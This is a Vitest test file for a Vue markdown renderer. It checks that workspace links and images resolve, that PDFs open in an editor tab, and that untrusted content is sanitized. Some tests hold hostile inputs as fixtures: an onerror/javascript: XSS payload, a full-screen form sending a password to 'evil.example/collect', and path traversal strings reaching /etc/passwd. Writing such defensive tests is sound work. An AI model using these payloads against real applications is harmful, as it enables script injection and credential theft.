import { afterEach, beforeEach, describe, expect, it, vi } from 'vitest'
import { flushPromises, mount } from '@vue/test-utils'
import { createPinia, setActivePinia } from 'pinia'
import { nextTick, ref } from 'vue'

import HarnessMarkdown from './HarnessMarkdown.vue'
import ImageLightbox from './ImageLightbox.vue'
import { harnessWorkspaceIdKey } from '@/lib/harnessWorkspaceContext'
import { useFileExplorerStore } from '@/stores/fileExplorer'
import { useEditorStore } from '@/stores/editor'
import { useSidePanelStore } from '@/stores/sidePanel'
import WorkspaceEditor from '@/components/editor/WorkspaceEditor.vue'
import {
  makeFileLink,
  resetWorkspaceFiles,
  workspaceFiles,
} from '@/services/workspaceFiles.fixtures'
import type { WorkspaceFileLink } from '@opencuria/chat-core/workspaceFiles'
import { present } from '@/components/queries.fixtures'

vi.mock('@/services/socket', () => ({
  listWorkspaceFiles: vi.fn(() => Promise.resolve({ entries: [] })),
  findWorkspaceFiles: vi.fn(),
}))
vi.mock('@/services/workspaceFiles', () => import('@/services/workspaceFiles.fixtures'))

const files = workspaceFiles()
const content = (path: string) => `https://files.test/content${path}`

vi.mock('@/services/editor.api', () => ({
  readEditorFile: vi.fn(() => new Promise(() => undefined)),
  saveEditorFile: vi.fn(),
}))

vi.mock('@/components/editor/MonacoEditor.vue', () => ({
  default: { name: 'MonacoEditor', template: '<div data-testid="monaco-editor" />' },
}))

function mountMarkdown(
  text: string,
  workspaceId = 'ws-1',
  extra: {
    compact?: boolean
    onPrimary?: boolean
    streaming?: boolean
    baseDirectory?: string
  } = {},
) {
  return mount(HarnessMarkdown, {
    props: { text, ...extra },
    global: {
      stubs: { ImageLightbox: true },
      provide: {
        [harnessWorkspaceIdKey as symbol]: ref(workspaceId),
      },
    },
  })
}

function click(element: Element, options: MouseEventInit = {}): boolean {
  return element.dispatchEvent(
    new MouseEvent('click', { bubbles: true, cancelable: true, ...options }),
  )
}

describe('HarnessMarkdown', () => {
  beforeEach(() => {
    vi.useRealTimers()
    setActivePinia(createPinia())
    vi.clearAllMocks()
    resetWorkspaceFiles()
  })

  afterEach(() => {
    useFileExplorerStore().reset()
    useEditorStore().reset()
    vi.restoreAllMocks()
    vi.useRealTimers()
  })

  it('resolves relative image paths to the same workspace path as absolute', async () => {
    const relative = mountMarkdown('![pic](a.png)')
    const dotted = mountMarkdown('![pic](./a.png)')
    await flushPromises()

    expect(files.link.mock.calls.map((call) => call[1])).toEqual([
      '/workspace/a.png',
      '/workspace/a.png',
    ])
    expect(relative.get('img').attributes('src')).toBe(content('/workspace/a.png'))
    expect(dotted.get('img').attributes('src')).toBe(content('/workspace/a.png'))
    expect(relative.get('img').attributes('alt')).toBe('pic')
  })

  it('resolves document images, HTML images and reference images from their directory', async () => {
    const wrapper = mountMarkdown(
      '![Relative](./images/photo.png)\n\n![Reference][photo]\n\n' +
        '[photo]: ../assets/Photo%20%C3%A4.png?v=1#preview\n\n' +
        '<img src="/workspace/shared.svg" alt="Absolute">',
      'ws-1',
      { baseDirectory: '/workspace/repo/docs' },
    )
    await flushPromises()
    expect(wrapper.findAll('img').map((img) => img.attributes('src'))).toEqual([
      content('/workspace/repo/docs/images/photo.png'),
      content('/workspace/repo/assets/Photo ä.png'),
      content('/workspace/shared.svg'),
    ])
    wrapper.unmount()
  })

  it('keeps document media sanitized and never fetches paths outside the workspace', async () => {
    const wrapper = mountMarkdown(
      '![Escape](../../../private.png)\n\n![Remote](https://example.com/photo.png)\n\n' +
        '<img src="javascript:alert(1)" onerror="alert(1)" alt="Unsafe">',
      'ws-1',
      { baseDirectory: '/workspace/repo/docs' },
    )
    await flushPromises()
    expect(files.link).not.toHaveBeenCalled()
    expect(wrapper.html()).not.toContain('javascript:')
    expect(wrapper.html()).not.toContain('onerror')
    expect(wrapper.get('img[alt="Remote"]').attributes('src')).toBe('https://example.com/photo.png')
    wrapper.unmount()
  })

  it('keeps untrusted markup from restyling or covering the app', () => {
    const wrapper = mountMarkdown(
      'Hi\n\n<style>body { display: none }</style>\n' +
        '<div style="position:fixed;inset:0" class="fixed inset-0 z-50">' +
        '<form action="https://evil.example/collect"><input type="password"></form></div>',
    )

    expect(wrapper.find('style').exists()).toBe(false)
    expect(wrapper.find('[data-md-html] [style]').exists()).toBe(false)
    expect(wrapper.find('[data-md-html] .fixed').exists()).toBe(false)
    expect(wrapper.find('form').exists()).toBe(false)
    expect(wrapper.text()).toContain('Hi')
    wrapper.unmount()
  })

  it.each([
    'sb-laden-konzept/sb-laden-konzept.pdf',
    '/workspace/sb-laden-konzept/sb-laden-konzept.pdf',
    './sb-laden-konzept/../sb-laden-konzept/sb-laden-konzept.pdf?download=1#page=2',
  ])('opens a PDF editor tab from a formatted file link: %s', async (href) => {
    const path = '/workspace/sb-laden-konzept/sb-laden-konzept.pdf'
    const store = useFileExplorerStore()
    useSidePanelStore().close()
    let resolveLink!: (value: WorkspaceFileLink) => void
    files.link.mockReturnValueOnce(
      new Promise((resolve) => {
        resolveLink = resolve
      }),
    )
    const wrapper = mountMarkdown(`**[Aktualisierte PDF öffnen](${href})**`)
    const viewer = mount(WorkspaceEditor)

    expect(wrapper.get('strong a').text()).toBe('Aktualisierte PDF öffnen')
    expect(wrapper.get('a').attributes('target')).toBeUndefined()
    expect(files.link).not.toHaveBeenCalled()
    expect(click(wrapper.get('strong a').element)).toBe(false)
    await flushPromises()
    expect(useSidePanelStore().isOpen).toBe(false)
    expect(store.selectedPath).toBe(path)
    expect(files.link).toHaveBeenCalledWith('ws-1', path, expect.any(AbortSignal))
    expect(viewer.find('[data-testid="editor-loading"]').exists()).toBe(true)

    resolveLink(makeFileLink(path))
    await flushPromises()
    expect(present(useEditorStore().activeTab).name).toBe('sb-laden-konzept.pdf')
    expect(viewer.get('iframe[title="PDF preview"]').attributes('src')).toBe(content(path))
    expect(useEditorStore().closeTab(present(useEditorStore().activeTab).id)).toBe(true)
    await nextTick()
    expect(viewer.find('[data-testid="workspace-editor"]').exists()).toBe(false)
    wrapper.unmount()
    viewer.unmount()
  })

  it.each([
    'https://example.com/plan.pdf',
    '//example.com/plan.pdf',
    'mailto:a@example.com',
    '#section',
    '?query=only',
    '../etc/passwd',
    '/tmp/plan.pdf',
    '/workspace/%2e%2e/etc/passwd',
    'bad%ZZ.pdf',
    'javascript:alert(1)',
  ])('does not intercept non-workspace or invalid links: %s', (href) => {
    const openPath = vi.spyOn(useFileExplorerStore(), 'openPath')
    const wrapper = mountMarkdown(`[Link](${href})`)
    expect(click(wrapper.get('a').element)).toBe(true)
    expect(openPath).not.toHaveBeenCalled()
    expect(files.link).not.toHaveBeenCalled()
    wrapper.unmount()
  })

  it('opens the shared lightbox for workspace images and closes it again', async () => {
    const wrapper = mountMarkdown('![Photo](photo.png)')
    await flushPromises()
    const trigger = wrapper.get('button[aria-haspopup="dialog"]')

    expect(trigger.attributes('aria-label')).toBe('Open image preview Photo')
    await trigger.trigger('click')
    expect(wrapper.getComponent(ImageLightbox).props()).toEqual({
      src: content('/workspace/photo.png'),
      alt: 'Photo',
      path: '/workspace/photo.png',
      workspaceId: 'ws-1',
      downloadUrl: 'https://files.test/download/workspace/photo.png',
    })
    wrapper.getComponent(ImageLightbox).vm.$emit('close')
    await wrapper.vm.$nextTick()
    expect(wrapper.findComponent(ImageLightbox).exists()).toBe(false)
    expect(wrapper.get('img').attributes('alt')).toBe('Photo')
    wrapper.unmount()
  })

  it.each(['click', 'Enter', ' '])('opens sanitized remote images via %s', async (activation) => {
    const wrapper = mountMarkdown('![Remote photo](https://example.com/photo.png)')
    const image = wrapper.get('img')

    expect(image.attributes('role')).toBe('button')
    expect(image.attributes('tabindex')).toBe('0')
    expect(image.attributes('aria-label')).toBe('Open image preview Remote photo')
    await image.trigger(activation === 'click' ? 'click' : 'keydown', { key: activation })
    expect(wrapper.getComponent(ImageLightbox).props('src')).toBe('https://example.com/photo.png')
    expect(files.link).not.toHaveBeenCalled()
    wrapper.unmount()
  })

  it('does not bypass markdown sanitization to make unsafe sources previewable', async () => {
    const wrapper = mountMarkdown('<img src="javascript:alert(1)" onerror="alert(1)" alt="Unsafe">')
    const image = wrapper.get('img')

    expect(image.attributes('src')).toBeUndefined()
    expect(image.attributes('onerror')).toBeUndefined()
    expect(image.attributes('role')).toBeUndefined()
    await image.trigger('click')
    expect(wrapper.findComponent(ImageLightbox).exists()).toBe(false)
    wrapper.unmount()
  })
})
